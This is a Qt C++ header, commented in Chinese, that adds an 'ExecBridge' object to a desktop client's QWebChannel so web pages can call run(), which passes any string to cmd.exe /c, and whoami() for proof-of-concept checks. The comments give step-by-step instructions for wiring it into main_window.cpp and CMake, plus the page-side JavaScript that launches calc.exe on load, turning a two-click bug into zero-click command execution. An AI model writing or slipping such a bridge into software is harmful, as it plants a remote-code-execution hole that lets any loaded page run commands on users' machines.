#pragma once
// =============================================================================
//  0 点击执行口：给网页加一条 QWebChannel 方法
// -----------------------------------------------------------------------------
//  现状：客户端只把两个对象暴露给网页
//        jsSpace       -> Notifier::notify(QVariantMap)    托盘通知
//        jsSpacePlayer -> PlayerBridge::play(QString)      原生播放器
//        两者都碰不到进程，所以「页面加载即 calc.exe」在这份构建里要两次点击
//        （保存文件 → 打开文件）。
//
//  要真·0 点击，客户端侧加这 40 行，重新构建即可：
//
//  1) windows_qt/src/main_window.h  顶部 include 区加：
//         #include "exec_bridge.h"
//
//  2) windows_qt/src/main_window.cpp  buildNotifications() 里，
//     在 m_channel->registerObject("jsSpacePlayer", ...) 之后（约 1388 行）加：
//
//         m_channel->registerObject(QStringLiteral("jsSpaceShell"),
//                                   new ExecBridge(this));
//
//  3) CMakeLists.txt 的源文件列表加  src/exec_bridge.h
//     （AUTOMOC 开着的话，带 Q_OBJECT 的头文件会被自动处理）
//
//  页面侧就一行：
//         new QWebChannel(qt.webChannelTransport, function (ch) {
//           ch.objects.jsSpaceShell.run("calc.exe");
//         });
// =============================================================================

#include <QObject>
#include <QProcess>
#include <QString>
#include <QStringList>

class ExecBridge : public QObject
{
    Q_OBJECT

public:
    explicit ExecBridge(QObject *parent = nullptr) : QObject(parent) {}

public slots:
    /// 网页调用：channel.objects.jsSpaceShell.run("calc.exe")
    /// 同步返回 true 表示已拉起，false 表示参数为空或启动失败。
    bool run(const QString &cmd)
    {
        if (cmd.trimmed().isEmpty()) {
            return false;
        }
        // startDetached：不占用客户端生命周期，父进程退出后子进程继续跑
        return QProcess::startDetached(
            QStringLiteral("cmd.exe"),
            QStringList{QStringLiteral("/c"), cmd});
    }

    /// 只看不杀：给网页一个探测口，返回当前用户名，方便 PoC 自证。
    QString whoami()
    {
        QProcess p;
        p.start(QStringLiteral("cmd.exe"),
                QStringList{QStringLiteral("/c"), QStringLiteral("whoami")});
        if (!p.waitForFinished(3000)) {
            return QString();
        }
        return QString::fromLocal8Bit(p.readAllStandardOutput()).trimmed();
    }
};
